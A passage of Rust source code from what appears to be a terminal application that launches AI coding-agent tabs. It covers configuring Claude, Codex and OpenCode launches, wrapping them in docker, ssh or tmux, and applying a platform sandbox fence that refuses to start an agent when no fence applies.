        opts.env.insert(OPENCODE_INLINE.into(), cfg);
    } else if !remote_agent_run
        && !assistant
        && runtime_spawn.is_none()
        && !opencode_inline_before_lanes
        && std::env::var_os(OPENCODE_INLINE).is_none()
    {
        if let Some(requested) = crate::services::local_drivers::opencode_spawn_model(&opts.cmd, &opts.args) {
            if let Some(cfg) = crate::services::local_drivers::opencode_loaded_models_config(requested.as_deref()) {
                let cfg = match opts.env.get(OPENCODE_INLINE) {
                    Some(lanes) => crate::services::root_mcp::merge_opencode_mcp(&cfg, lanes),
                    None => cfg,
                };
                opts.env.insert(OPENCODE_INLINE.into(), cfg);
            }
        }
    }

    // A local-model Claude Code waits out a long prompt re-read instead of
    // dropping it after Claude Code's 5 idle minutes (`LOCAL_CLAUDE_TIMEOUT_ENV`).
    // A value the user set, in the app's environment or the tab's, wins.
    // A runtime tab's Claude Code (`claude --model <m>` with `local_runtime`)
    // is one too: its environment was set by the runtime spawn step above.
    let runtime_claude = runtime_spawn.is_some() && opts.cmd == "claude";
    if runtime_claude || crate::services::local_drivers::is_local_claude_line(&opts.cmd, &opts.args) {
        crate::services::local_drivers::add_local_claude_timeouts(&mut opts.env, |name| std::env::var_os(name).is_some());
    }

    // A chat's launch: its home first (Codex's catalog is written into it),
    // then the argv and env the profile pins, with the lane `grant_lanes` just
    // granted. The home is kept for the fence arm below.
    let mut assistant_home = None;
    if let Some(plan) = &assistant_plan {
        let (chat_dir, local) = (plan.chat_dir.clone(), plan.launch.cli.is_local());
        let home = home_off_thread("Assistant home", move || {
            crate::services::agent_home::prepare_assistant_home(local, &chat_dir)
        })
        .await?;
        let provider = match (plan.launch.cli, plan.launch.model.as_deref()) {
            (crate::services::assistant::AssistantCli::OpenCodeLocal, Some(model)) => {
                Some(crate::services::local_drivers::opencode_assistant_provider(model))
            }
            _ => None,
        };
        // A reattach was granted no lane (above): name the web lane's url so a
        // local profile still builds the command line tmux will ignore.
        let reattach_url = (verdict != Reattach::Create)
            .then(crate::services::root_mcp::runtime)
            .flatten()
            .map(|runtime| crate::services::root_mcp::web_endpoint_url(runtime.port));
        resume_claim = assemble_assistant_launch(&mut opts, plan, &home.dir, provider.as_deref(), reattach_url.as_deref())?;
        assistant_home = Some(home);
    }

    // OpenCode 2's launch flags. A remote or container run keeps its line as
    // typed: its binary is the far host's or the image's.
    // A model the line names moves into the tab's inline config for the full
    // TUI, over the app's own inline config when the tab has none (which the
    // tab's then replaces, so it is carried in whole).
    if opts.cmd == "opencode" && !remote_agent_run && !opts.sandbox {
        let ambient = std::env::var(OPENCODE_INLINE).ok();
        let mut inline = opts.env.get(OPENCODE_INLINE).cloned();
        crate::services::opencode_session::v2_launch_args(&mut opts.args, &mut inline, ambient.as_deref(), !assistant);
        if let Some(config) = inline {
            opts.env.insert(OPENCODE_INLINE.into(), config);
        }
    }

    // The agent's hooks report its turn state under its tab uid; bind that uid
    // to this PTY so the report reaches the tab's own marks, and drop any
    // record a previous run of the same tab left behind (see agent_turn). A
    // turn in flight is a leftover only if its process died: a tab whose tmux
    // session still runs (the headless owner kept it while no window was
    // open, or the window crashed) only reattaches, and its agent may well be
    // mid-turn right now.
    let left = match opts.env.get(crate::app_env!("TAB_UID")).cloned() {
        Some(uid) => {
            let project = opts.project_id.clone();
            let session_runs = match opts.tmux_session.clone() {
                // The listing above already knows (one `tmux ls` for the tab).
                Some(_) if local_session.is_some() => local_session.as_ref().is_some_and(|plan| plan.exists),
                Some(session) if crate::services::agent_turn::turn_in_flight(&uid, project.as_deref()) => {
                    let (host, local_only) = (opts.remote_host_id.clone(), opts.local_only);
                    let project = project.clone();
                    app_core::rt::spawn_blocking(move || {
                        reattaches_session(project.as_deref(), host.as_deref(), &session, local_only)
                    })
                    .await
                    .unwrap_or(false)
                }
                _ => false,
            };
            let left = crate::services::agent_turn::bind_tab(&uid, &opts.id, project.as_deref(), session_runs);
            // A local Codex ends a turn that failed on the API (a usage limit)
            // without its `Stop` hook; its rollout says so (`agent_turn`).
            if opts.cmd == "codex" && !remote_agent_run && !assistant {
                crate::services::agent_turn::watch_codex_rollout(&uid);
            }
            // A local Claude question declined with Esc fires no hook; its
            // transcript says so (`agent_turn::settle_claude_turn`).
            if opts.cmd == "claude" && !remote_agent_run && !assistant {
                crate::services::agent_turn::watch_claude_transcript(&uid);
            }
            // Per-turn checkpoints (`services::checkpoints`): only a local
            // project's agent tab gets a folder; remote, root, Host-session
            // and assistant tabs are unbound. The folder is found among the
            // fence roots (`projects.json` / `boxes.json`), never from the tab.
            let local_project = !project
                .as_deref()
                .is_some_and(|id| crate::services::remote::remote_target_for(id).is_some());
            let checkpoint_roots = fence_roots
                .as_deref()
                .filter(|_| agent_spawn && !assistant && !remote_agent_run && !opts.host_session && local_project);
            // The previous run's record shows its hooks work: no turn state
            // then means idle (a restore needs no "can't tell" confirmation).
            let turns_known = left.cut_off || left.resting || left.live.is_some();
            let key = crate::services::checkpoints::bind(&uid, &opts.cwd, project.as_deref(), &opts.cmd, checkpoint_roots, turns_known);
            (left, key)
        }
        None => Default::default(),
    };
    let (left, checkpoint_key) = left;
    let (interrupted, resting, live_turn) = (left.cut_off, left.resting, left.live);

    // Codex resume, without the hook. Codex will not run Tabtivity's SessionStart
    // hook until the user trusts it (`/hooks`), and an untrusted hook fails
    // silently — so nothing recorded a tab's live session id and every restored
    // Codex tab came back blank. Follow Codex's own rollout logs instead and
    // record the id in the same place the hook would have; `resolve_codex_session`
    // above then picks it up on the next spawn, unchanged. Tracked here, while
    // `cmd`/`cwd`/`env` still describe the tab itself — after the wrapping below
    // they describe `docker`/`ssh`.
    if opts.cmd == "codex" && crate::services::agent_session::codex_binder_enabled(opts.project_id.as_deref()) {
        // A remote tab's Codex runs on the far host, so its rollouts (and its
        // cwd) are over there; the local sessions tree would only mis-attribute
        // someone else's. `local_only` tabs of a remote project are the exception
        // — they run here, in the local mirror cwd resolved above.
        let is_remote = !opts.local_only
            && opts
                .project_id
                .as_deref()
                .is_some_and(|id| crate::services::remote::remote_target_for(id).is_some());
        if let Some(uid) = opts
            .env
            .get(crate::app_env!("TAB_UID"))
            .filter(|_| !is_remote)
            .cloned()
        {
            // Args at this point are `["resume", <id>]` iff we just resumed a
            // recorded session — hand that id over so the binder claims it for
            // this tab rather than offering it to a sibling.
            let resumed = opts
                .args
                .iter()
                .position(|a| a == "resume")
                .and_then(|i| opts.args.get(i + 1))
                .cloned();
            crate::services::codex_bind::track(
                &opts.id,
                &uid,
                std::path::Path::new(&opts.cwd),
                opts.project_id.as_deref(),
                resumed,
            );
        }
    }

    // Claude remote control (global setting `agent_remote_control`, default ON,
    // overridable per project — O#59): spawn `claude` agent tabs with
    // `--remote-control` so the running session can be monitored/steered from
    // the Claude app/web. Only Claude has this flag. Applied here — after
    // session resolution but before ssh/docker wrapping — so it rides into the
    // wrapped command for remote/sandboxed tabs too. Guarded against
    // duplicates so a re-spawn never stacks the flag.
    // Never for the root console: `--remote-control` is what puts a session in
    // the Claude phone app, and the root scope's rights must not be reachable
    // from a phone by any route (it is absent from Tabtivity Mobile's catalog too).
    // Nor for a subcommand (`claude auth login`, a sign-in tab), which refuses
    // the session's flags. Nor for a local tab that runs on the user's
    // Anthropic key through the API proxy (`agent_api_keys`, `api_proxy`):
    // Claude refuses Remote Control while `ANTHROPIC_AUTH_TOKEN` is set or
    // `ANTHROPIC_BASE_URL` points at a non-Anthropic host, and shows a failure
    // notice instead.
    if opts.cmd == "claude"
        && !root_agent
        && !assistant
        // Never for a tab on a local runtime: its Claude talks to that
        // runtime only, and Remote Control would put it in the Claude app.
        && opts.local_runtime.is_none()
        // Nor on a model server of its machine (`host_spawn`): the same.
        && opts.host_runtime.is_none()
        && !crate::services::agent_fence::runs_subcommand(&opts.args)
        && resolve_agent_remote_control(opts.project_id.as_deref())
        && !opts.args.iter().any(|a| a == "--remote-control")
        && !local_claude_keyed(&opts, remote_agent_run)
        // Nor for one that will run on the saved long-lived token
        // (`claude_token`, no shared login): Claude refuses Remote Control on
        // an inference-only token.
        && !crate::services::claude_token::injects_local(&opts, remote_agent_run)
    {
        opts.args.push("--remote-control".to_string());
    }

    // A local `claude setup-token` tab (Manage CLIs → Generate token): its
    // token is read off the screen into the keyring once it prints.
    if !remote_agent_run && !opts.sandbox && crate::services::claude_token::is_setup_token(&opts.cmd, &opts.args) {
        crate::services::claude_token::watch_setup_tab(opts.id.clone(), opts.tmux_session.clone());
    }

    // Container (Docker) and ssh-remote wrapping are mutually exclusive: the
    // project container is local-only. When `opts.sandbox` is set (frontend
    // marks shell+agent tabs of a container-toggled local project), rewrite the
    // resolved command into a `docker exec` into the project's session-lived
    // container (created on demand); otherwise fall back to ssh wrapping for
    // remote projects. Both run after agent-session resolution so resume
    // args/env ride into whichever wrapper applies. `local_only` tabs (e.g.
    // Ollama `local_agent`) must run on the host verbatim, so they take neither
    // path — the `local_only` guard on the container branch preserves that
    // invariant even if a tab were ever marked both `sandbox` and `local_only`.
    if !opts.sandbox {
        // A respawn of a tab that was containerized before the toggle flipped
        // off: its old in-container process outlives the docker-exec client the
        // respawn replaces — reap it (cheap no-op for never-containerized tabs).
        crate::services::sandbox::kill_tab_process(&opts.id);
    }
    // What runs in the tab may still read the app's variables by their old
    // names (a hook an older build registered in a config the app does not
    // own, a user's script): export both, here before a wrapper turns the
    // environment into an argv, and once more before the spawn for what the
    // wrappers add. A no-op while the prefix is unchanged.
    crate::brand::PAIR.export_both(&mut opts.env);
    let mut drop_dir = crate::terminal::DropTarget::Local(opts.cwd.clone().into());
    // Which boundary actually wrapped the spawn: the fence match below lets a
    // local agent's "container" / "remote host" decision through only when
    // its wrap really ran (screen 2026-11-12 H1).
    let mut docker_wrapped = false;
    let mut ssh_wrapped = false;
    if opts.sandbox && !opts.local_only {
        // Every host, Windows included: the mount destinations and `-w` are
        // spelled for the container by `sandbox::container_path`, so a `C:\`
        // project lands at `/c/…` inside the Linux container.
        crate::services::sandbox::wrap_pty_options_docker(&mut opts)?;
        // A container tab's tabs-lane token is minted inside the wrap, after the
        // guard above was taken: roll it back with the rest if the spawn fails.
        if let Some(guard) = mcp_spawn_guard.as_mut() {
            guard.absorb(&opts.env);
        }
        docker_wrapped = true;
    } else if !opts.local_only {
        // `wrap_pty_options` below spawns a bare `ssh` with no BatchMode and no
        // askpass — it only ever rides an already-authenticated ControlMaster.
        // The pool is normally primed at project activation, but that master can
        // die quietly (keepalive kill on a dropped VPN/laptop sleep, or an HPC
        // job's long queue wait past `ControlPersist`) long before this tab opens.
        // Re-run the same silent connect used at activation here, best-effort:
        // on a healthy headless host this re-authenticates via the saved
        // password/askpass with no prompt, so the tab's own ssh always has a live
        // master to ride; on a genuinely unreachable host it fails harmlessly and
        // today's raw-ssh fallback (with its native prompt) still applies.
        if let Some(project_id) = opts.project_id.clone() {
            let host_id = opts
                .remote_host_id
                .clone()
                .unwrap_or_else(|| crate::services::remote::PRIMARY_HOST.to_string());
            // …but that convenience is also an unattended dial. This same call
            // runs for a tab *restored at relaunch*, where nobody has asked for
            // anything: it would open a ControlMaster on the host and, for a
            // tmux-wrapped tab, a tmux server with it. On a machine tagged HPC
            // that is precisely what the tag forbids, so refuse with the
            // `HPC_GUARD` sentinel and let the frontend offer "connect and open".
            // Once the user *has* connected the project the pool holds a standing
            // authorization (`services::remote::connect_host`), so a tab opened
            // by hand after that is allowed — which is the only distinction this
            // seam can make: `pty_spawn` receives identical options for a restore
            // and for a click.
            if let Some(target) =
                crate::services::remote::remote_target_for_host(&project_id, &host_id)
            {
                let spec = &target.spec;
                crate::services::ssh_common::authorize_dial(
                    &spec.user,
                    &spec.host,
                    spec.port,
                    crate::services::ssh_common::ambient_intent(&spec.user, &spec.host, spec.port),
                )?;
                // Only a remote project needs the pool. A local one has nothing
                // to dial, and a headless spawn (no window, `pool` is `None`)
                // must still start it.
                let Some(pool) = pool else {
                    return Err(format!(
                        "terminal: tab '{}' needs a window's remote pool to reach project '{project_id}'",
                        opts.id
                    ));
                };
                let _ = crate::services::remote::connect_host(pool, &project_id, &host_id, None).await;
            }
        }
        // The saved Claude token for a remote Claude tab, sent over ssh's
        // environment channel; the host uses it only without its own login.
        // The token not for a tab on a model server of its machine: it never
        // carries a cloud credential (`host_spawn`, decision 8).
        if crate::services::ssh_exec::remote_target_of(&opts).is_some() {
            if host_plan.is_none() {
                crate::services::claude_token::inject_remote(&mut opts);
            }
            keep_remote_codex_in_process(&mut opts);
        }
        // A tab on a model server of its machine: the owner check over the
        // live master (every spawn, restore and reattach), then its wiring and
        // key; a refusal starts nothing.
        let host_launch = match (&host_plan, crate::services::ssh_exec::remote_target_of(&opts)) {
            (Some(plan), Some(target)) => {
                let Some(pool) = pool else {
                    return Err(format!("{}: {} is not connected", crate::commands::remote_runtime::HOST_DISCONNECTED, target.spec.host));
                };
                let launched = crate::services::local_runtime::host_spawn::launch(plan, target.spec.local_model_home(), pool).await?;
                if let Some(uid) = opts.env.get(crate::app_env!("TAB_UID")) {
                    crate::services::local_runtime::host_spawn::remember_tab(uid);
                }
                Some(launched)
            }
            _ => None,
        };
        if let Some(spec) = crate::services::ssh_exec::wrap_pty_options_with(&mut opts, host_launch.as_ref())? {
            ssh_wrapped = true;
            drop_dir = crate::terminal::DropTarget::Remote(Box::new(spec));
        }
    }
    // A host-model tab runs only through its machine's wrap: anything else
    // (a container, a tab that resolved to here) starts nothing.
    if host_plan.is_some() && !ssh_wrapped {
        return Err(format!(
            "{}: the model server is on a remote machine, and this tab would not run there",
            crate::services::local_runtime::launch::NOT_HERE
        ));
    }

    // A compatible host Codex TUI stays in-process: its detached app-server
    // daemon would put a socket in this tab's private fence /tmp, which a
    // sibling tab cannot reach. Older releases do not accept this flag.
    if opts.cmd == "codex"
        && crate::services::agent_versions::codex_runs_tui(&opts.args)
        && !opts.args.iter().any(|a| a == "--no-daemon")
        && crate::services::agent_registry::codex_takes_no_daemon()
    {
        opts.args.push("--no-daemon".to_string());
    }

    // Apply the outer fence boundary (bubblewrap on Linux, sandbox-exec on
    // macOS) after docker/ssh selection but before local tmux.  This keeps the
    // tmux server on the host while the command *inside* its session is
    // fenced.  A missing/blocked fence tool fails closed.
    let mut fenced_scope: Option<String> = None;
    let mut fence_view: Option<crate::services::agent_privacy::FenceView> = None;
    // An agent in the project's container sees the whole mounted folder, and the
    // container has no mask (`wrap_pty_options_docker` refuses to start one where a
    // locked folder is): record that, so turning Local models only on for a folder
    // inside the mount ends it.
    if agent_spawn && opts.sandbox && !opts.local_only {
        let dir = opts.project_id.as_deref().and_then(crate::services::sandbox::project_dir_for).unwrap_or_else(|| opts.cwd.clone());
        fence_view = Some(crate::services::agent_privacy::container_fence_view(&dir));
    }
    // Every agent tab that runs on the host, fenced or not, for the pill's
    // live check (`agent_fence::live_unfenced_by_scope`). Taken before the
    // fence and tmux rewrites replace `cmd`.
    let host_agent_tab = (fence_roots.is_some()
        && !opts.sandbox
        && opts.cmd != "ssh"
        && !crate::services::sandbox::is_engine_cmd(&opts.cmd))
        .then(|| crate::services::agent_fence::HostAgentTab {
            scope_id: opts.project_id.clone().unwrap_or_else(|| "root".to_string()),
            agent_cmd: opts.cmd.clone(),
            tmux_session: opts.tmux_session.clone(),
        });
    let spawned_tab_id = opts.id.clone();
    let mut features: Option<LocalAgentFeatures> = None;
    // The CLI before the fence wrap renames the program.
    let agent_cli = std::path::Path::new(&opts.cmd).file_stem().map(|s| s.to_string_lossy().into_owned()).unwrap_or_default();
    // What the root tab's MCP session records as its projects grant: the
    // paths the fence argv bound when fenced, everything when the agent runs
    // unfenced (it already reads everything).
    let mut root_projects = crate::services::root_mcp::ProjectsGrant::All;
    // A runtime Codex tab's provider block goes into the home one of the two
    // local arms below prepares; no other arm runs it, and it is refused then.
    let runtime_codex = runtime_spawn.as_ref().and_then(|spawn| spawn.codex.as_ref());
    let mut codex_placed = false;
    if let Some(roots) = fence_roots.as_deref() {
        let decision = crate::services::agent_fence::decide(
            &opts,
            roots.to_vec(),
            remote_agent_run,
            crate::services::agent_fence::platform_fenceable(),
            crate::services::agent_fence::platform_accepted(),
            crate::services::agent_fence::bwrap_available(),
        );
        let local_agent = opts.cmd != "ssh" && !crate::services::sandbox::is_engine_cmd(&opts.cmd);
        let scope_id = crate::services::agent_home::scope_of(opts.project_id.as_deref());
        let push_scope = push_fence_scope(&decision, local_agent, &scope_id);
        let push_unfenced_host = push_unfenced_host(&decision, local_agent);
        match decision {
            crate::services::agent_fence::FenceDecision::Fenced { .. } if local_agent => {
                // The scope's Tabtivity-owned home (`services::agent_home`), the
                // agent's `$HOME` from here on: bound by the Linux fence, set
                // by environment where the fence cannot redirect a path. A
                // local-model tab gets the scope's local-model home instead.
                let home = match assistant_home.take() {
                    Some(home) => home,
                    None => prepare_agent_home(&scope_id, roots, opts.local_model).await?,
                };
                trust_added_box_roots(&agent_cli, &home.dir, &added_box_roots).await;
                place_codex_runtime(&mut opts, &home.dir, runtime_codex).await?;
                codex_placed = true;
                #[cfg(target_os = "linux")]
                crate::services::agent_fence::wrap_pty_options_bwrap(
                    &mut opts, roots, &scope_id, &home.dir,
                )?;
                #[cfg(target_os = "macos")]
                crate::services::agent_fence::wrap_pty_options_sandbox_exec(
                    &mut opts, roots, &scope_id, &home.dir,
                )?;
                // Unreachable where no fence exists (`decide` never answers
                // `Fenced` there); the home is still prepared for symmetry.
                #[cfg(not(any(target_os = "linux", target_os = "macos")))]
                let _ = &home;
                features = Some(LocalAgentFeatures {
                    cli: agent_cli.clone(), cwd: opts.cwd.clone(), home: home.dir.clone(),
                    sandbox: crate::services::agent_features::Sandbox::Fenced,
                });
                root_projects = match crate::services::agent_fence::take_root_projects_granted(&opts.id) {
                    Some(paths) => crate::services::root_mcp::ProjectsGrant::Paths(paths),
                    None => crate::services::root_mcp::ProjectsGrant::Hidden,
                };
                fence_view = crate::services::agent_fence::take_fence_view(&opts.id);
                fenced_scope = Some(scope_id);
            }
            // The root console's Host session: unfenced, in Tabtivity's own
            // `host` home, sharing the logins. Never a project's default.
            crate::services::agent_fence::FenceDecision::NotApplicable {
                reason: crate::services::agent_fence::HOST_SESSION_REASON,
            } if local_agent => {
                let home = home_off_thread("Host session home", crate::services::agent_home::prepare_host_home).await?;
                features = Some(LocalAgentFeatures {
                    cli: agent_cli.clone(), cwd: opts.cwd.clone(), home: home.dir.clone(),
                    sandbox: crate::services::agent_features::Sandbox::HostSession,
                });
                for (k, v) in crate::services::agent_fence::home_env(&home.dir, &crate::paths::home_dir(), &opts.cmd) {
                    opts.env.entry(k).or_insert(v);
                }
                crate::services::agent_auth::apply_fence_env(&opts.cmd, &mut opts.env);
                crate::services::agent_install::apply_unfenced_env(&opts.cmd, &mut opts.env);
                opts.env.insert(crate::app_env!("HOST_SESSION").into(), "1".into());
                mark_unfenced_agent(&mut opts.env);
                add_home_helpers_to_path(&mut opts.env, &home.dir);
                // Last: it may put `agent_exec` in front of the CLI.
                inject_api_keys(&mut opts, &scope_id)?;
            }
            // No fence on this platform (Windows): the same Tabtivity-owned home
            // and shared logins, by environment; the rights are the user's.
            crate::services::agent_fence::FenceDecision::NotApplicable { reason: "platform" }
                if local_agent =>
            {
                let home = match assistant_home.take() {
                    Some(home) => home,
                    None => prepare_agent_home(&scope_id, roots, opts.local_model).await?,
                };
                trust_added_box_roots(&agent_cli, &home.dir, &added_box_roots).await;
                place_codex_runtime(&mut opts, &home.dir, runtime_codex).await?;
                codex_placed = true;
                features = Some(LocalAgentFeatures {
                    cli: agent_cli.clone(), cwd: opts.cwd.clone(), home: home.dir.clone(),
                    sandbox: crate::services::agent_features::Sandbox::Unfenced,
                });
                for (k, v) in crate::services::agent_fence::home_env(&home.dir, &crate::paths::home_dir(), &opts.cmd) {
                    opts.env.entry(k).or_insert(v);
                }
                crate::services::agent_auth::apply_fence_env(&opts.cmd, &mut opts.env);
                crate::services::agent_install::apply_unfenced_env(&opts.cmd, &mut opts.env);
                mark_unfenced_agent(&mut opts.env);
                add_home_helpers_to_path(&mut opts.env, &home.dir);
                inject_api_keys(&mut opts, &scope_id)?;
            }
            // Fail closed on a fence-less platform too: the tab that asked
            // shows the acceptance prompt and retries once it is given.
            crate::services::agent_fence::FenceDecision::PlatformUnaccepted => {
                return Err(crate::services::agent_fence::platform_unaccepted_message());
            }
            crate::services::agent_fence::FenceDecision::Unavailable => {
                return Err(crate::services::agent_fence::fence_unavailable_message());
            }
            // An ssh or docker process (`!local_agent`) carries its own
            // boundary. A local agent no arm above handled runs only where
            // that boundary really applied; anything else fails closed.
            other => {
                if local_agent && !unfenced_local_agent_allowed(&other, docker_wrapped, ssh_wrapped) {
                    return Err(format!(
                        "terminal: tab '{}' was not started: no agent fence applies to it ({other:?})",
                        opts.id
                    ));
                }
            }
        }
        if runtime_codex.is_some() && !codex_placed {
            return Err(format!("{}: Codex on a local runtime runs only in its scope's local-model home", crate::services::local_runtime::launch::NOT_HERE));
        }
        // A chat runs only in the two arms above, each of which takes its home:
        // any other decision (an unforeseen `NotApplicable`) leaves it unused,
        // and the chat is refused rather than run unfenced.
        if assistant_home.is_some() {
            return Err(format!("{} chat was not started: no agent fence applies to it", crate::brand::ASSISTANT_NAME));
        }
        // The Pusher binding records where its preflight runs (gap 18): the
        // token was minted above, before the fence was decided. A wrap that
        // failed returned already, so the scope is the tab's real fence.
        if let (Some(token), Some(scope)) = (push_token.as_deref(), push_scope.as_deref()) {
            crate::services::root_mcp::tokens().stamp_push_fence_scope(token, scope);
        }
        // No fence on this platform: the binding says so, and the preflight
        // runs an approved hook on the host (2442g).
        if let (Some(token), true) = (push_token.as_deref(), push_unfenced_host) {
            crate::services::root_mcp::tokens().stamp_push_unfenced_host(token);
        }
    }

    // Phase 2 of the reattach (`root_mcp_reattach`), once every binding is
    // final (the push binding's fence scope just above). A revival swaps each
    // fresh session whose identity matches the recorded one for the recorded
    // hash and revokes the rest; a lane that does not come back leaves the tab
    // stale. A session this launch creates gets its row, written at commit.
    let mut mcp_record = None;
    if let Some(listener) = crate::services::root_mcp::root_mcp_reattach::listener() {
        use crate::services::root_mcp::root_mcp_reattach as reattach;
        if let (Some(row), Some(session)) = (revive_row, opts.tmux_session.clone()) {
            let fresh: Vec<String> = crate::services::root_mcp::LANE_TOKEN_ENVS
                .iter()
                .filter_map(|var| opts.env.get(*var))
                .map(|token| crate::services::root_mcp::token_hash(token))
                .collect();
            let outcome = reattach::revive(crate::services::root_mcp::tokens(), &opts.id, &session, opts.project_id.as_deref(), &row, &fresh);
            if let Some(guard) = mcp_spawn_guard.as_mut() {
                guard.retarget(&outcome.retarget);
            }
            mcp_stale = outcome.lost;
            mcp_record = Some(McpRecord::Revived { session, row, outcome });
        } else if let (Some((session, _)), false) = (mcp_stamped.as_ref(), assistant) {
            mcp_record = reattach::created_row(
                crate::services::root_mcp::tokens(),
                &opts.env,
                listener,
                opts.project_id.clone(),
                &agent_stem,
                agent_local_model,
            )
            .map(|row| McpRecord::Created { session: String::clone(session), row });
        }
    }
    // A revived session is attached, never created: its environment is not
    // the agent's, and no fresh token rides into it.
    if reviving {
        for var in crate::services::root_mcp::LANE_TOKEN_ENVS {
            opts.env.remove(*var);
        }
    }

    // Before the agent process exists, so no tool call can see the default.
    if root_agent && root_projects != crate::services::root_mcp::ProjectsGrant::Hidden {
        crate::services::root_mcp::mark_tab_projects_readable(&opts.id, root_projects);
    }

    // Persistent LOCAL (tmux) sessions (TODO #85): a tab that resolved to a LOCAL
    // spawn — i.e. ssh/docker wrapping did NOT rewrite it — and carries a
    // `tmux_session` name is wrapped in a tmux session on this machine, so the run
    // survives a Tabtivity crash and the tab reattaches on restart. A remote tab is
    // now `cmd == "ssh"` (its tmux is inside the remote command) and a container tab
    // is `cmd == "docker"` (or `podman` on a server), so both are skipped. No-op on Windows / without tmux.
    crate::brand::PAIR.export_both(&mut opts.env);
    #[cfg(unix)]
    if opts.tmux_session.is_some() && opts.cmd != "ssh" && !crate::services::sandbox::is_engine_cmd(&opts.cmd) {
        // On a hosted server the tmux server is its own unit's (`tmux -L
        // <slug>`, started by systemd), so a pane does not inherit this
        // daemon's PATH the way a desktop's tmux inherits the window's: carry
        // it, the agent shims first — a CLI typed into a shell tab then runs
        // fenced, with the administrator's key where chosen (plan §5.4).
        if crate::services::server::is_server() {
            if let Some(path) = crate::paths::effective_path() {
                opts.env.entry("PATH".into()).or_insert_with(|| path.to_string_lossy().into_owned());
            }
        }
        drop_api_keys_for_old_tmux(&mut opts)?;
        let mux = crate::services::session_mux::mux();
        mux.wrap(&mut opts);
        if host_attach_only {
            attach_only_client(&mut opts, mux.as_ref());
        }
    }
    // Windows: the session host takes what tmux would wrap on Unix, agents
    // only (`session_host::route`). The wrap only marks the launch; the
    // window's spawn sends this very argv and environment in a create-or-
    // attach `Spawn`, so a live session (a restart) reattaches and its
    // `--resume` command is ignored.
    //
    // A tab the host would have taken, were its setting on, first asks a
    // running host for its session: alive, it is attached to (attach-only),
    // never started a second time in-process. All of it reads files, the
    // PATH or the pipe: off the async workers.
    #[cfg(windows)]
    {
        let (routed, attach_only) = app_core::rt::spawn_blocking(move || {
            let settings = storage::settings_path();
            let persist = || {
                storage::read_json::<crate::schema::Settings>(&settings).unwrap_or_default().persist_local_sessions()
            };
            let facts = host_route_facts(&opts, agent_launch, crate::services::session_mux::winhost::flag_on(&settings), persist);
            let via = host_launch_via(&facts, opts.tmux_session.as_deref(), crate::services::session_mux::winhost::probe_live_session)?;
            match via {
                HostVia::Wrap => crate::services::session_mux::mux().wrap(&mut opts),
                HostVia::AttachOnly => opts.mux_wrapped = true,
                HostVia::InProcess => {}
            }
            Ok::<_, String>((opts, via == HostVia::AttachOnly))
        })
        .await
        .map_err(|e| format!("launch: {e}"))??;
        opts = routed;
        host_attach_only = (host_attach_only && opts.mux_wrapped) || attach_only;
    }

    Ok(PreparedLaunch {
        opts,
        interrupted,
        resting,
        live_turn,
        checkpoint_key,
        mcp_spawn_guard,
        resume_claim,
        fenced_scope,
        host_agent_tab,
        features,
        privacy_check: privacy_check.map(|check| crate::services::agent_privacy::SpawnCheck { view: fence_view.clone(), ..check }),
        fence_view,
        spawned_tab_id,
        generation,
        tunnel_claim,
        drop_dir: Some(drop_dir),
        ai,
        host_attach_only,
        mcp_stale,
        mcp_adopted,
        mcp_stamped,
        mcp_record,
    })
}

/// What a launch writes to the reattach record at commit
/// (`root_mcp_reattach`).
enum McpRecord {
    /// A session this launch creates, with the lanes it was granted.
    Created { session: String, row: crate::services::root_mcp::root_mcp_reattach::Row },
    /// A session this launch revived from `row`.
    Revived {
        session: String,
        row: crate::services::root_mcp::root_mcp_reattach::Row,
        outcome: crate::services::root_mcp::root_mcp_reattach::Outcome,
    },
}

impl McpRecord {
    /// Write the row. A revival first re-stamps the session with this run's
    /// nonce and its first revived lane's hash, so the next reattach in this
    /// run reads its own stamp and adopts; where the backend cannot re-stamp,
    /// the row keeps the old nonce and no later run revives it again.
    fn apply(self) {
        use crate::services::root_mcp::root_mcp_reattach as reattach;
        let Some(listener) = reattach::listener() else { return };
        match self {
            McpRecord::Created { session, row } => listener.write_row(&session, row),
            McpRecord::Revived { session, row, outcome } => {
                let Some(first) = outcome.revived.iter().find_map(|lane| lane.hash.clone()) else {
                    listener.drop_session(&session);
                    return;
                };
                let mark = crate::services::root_mcp::root_mcp_mark::Mark {
                    nonce: listener.nonce().to_string(),
                    grant: Some(first.clone()),
                    port: listener.port(),
                }
                .render();
                let mux = crate::services::session_mux::mux();
                let restamped = mux.restamp_mcp(&session, &mark).is_ok();
                // The attach found no session (it ended after the listing):
                // nothing holds the revived tokens, which go with the tab's
                // PTY; neither does the row stay.
                if !restamped && matches!(mux.has(&session), Ok(false)) {
                    listener.drop_session(&session);
                    return;
                }
                let row = reattach::revived_row(row, &outcome, restamped.then_some((listener.nonce(), first.as_str())));
                listener.write_row(&session, row);
            }
        }
    }
}

/// A launch that may only *attach* to its live session
/// (`PreparedLaunch::host_attach_only`: a revival, a rejoin let through the
/// AI switch) on a backend whose client is a process (tmux): its
/// create-or-attach argv becomes the attach client's, which never creates
/// the session — gone meanwhile, the client exits instead of starting a new
/// agent. A backend that attaches by stream (the Windows session host) is
/// left as it is: its spawn sends `Attach` alone for such a launch.
#[cfg_attr(not(unix), allow(dead_code))]
fn attach_only_client(opts: &mut PtyOptions, mux: &dyn crate::services::session_mux::SessionMux) {
    let Some(session) = opts.tmux_session.clone().filter(|_| opts.mux_wrapped) else { return };
    if let Ok(client) = mux.attach_client(&session, false) {
        opts.cmd = client.program.to_string_lossy().into_owned();
        opts.args = client.args;
        opts.env.extend(client.env);
    }
}

/// The Local models only re-check once a spawn is registered (the window's PTY, the
/// phone's detached session) and committed: both gates read the setting before the
/// process existed, and the switch's sweep snapshots only registered ones, so a spawn
/// in between is judged here (`agent_privacy::recheck_spawn`). `Err` is the refusal;
/// the caller then ends what it started. Nothing to do for a spawn that is no agent;
/// one registry read off the async runtime otherwise.
pub async fn recheck_privacy(check: Option<crate::services::agent_privacy::SpawnCheck>) -> Result<(), String> {
    let Some(check) = check else { return Ok(()) };
    app_core::rt::try_blocking("Local models only", move || crate::services::agent_privacy::recheck_spawn(&check)).await
}

/// Whether a launch runs an AI, for the AI switch: an agent by the fence's
/// own reading, or a chat assistant — but not a CLI's sign-in
/// (`lib/agents/signInLaunch.ts`: `<cli> login …` / `<cli> auth login …`),
/// which talks to no model.
pub fn is_ai_spawn(opts: &PtyOptions) -> bool {
    opts.assistant.is_some()
        || opts.host_runtime.is_some()
        || (crate::services::agent_fence::is_agent(opts) && !is_sign_in_argv(&opts.args))
}

/// An agent launch, a sign-in included: what the Windows session host takes
/// ([`host_route_facts`]), where [`is_ai_spawn`] is what the AI switch stops.
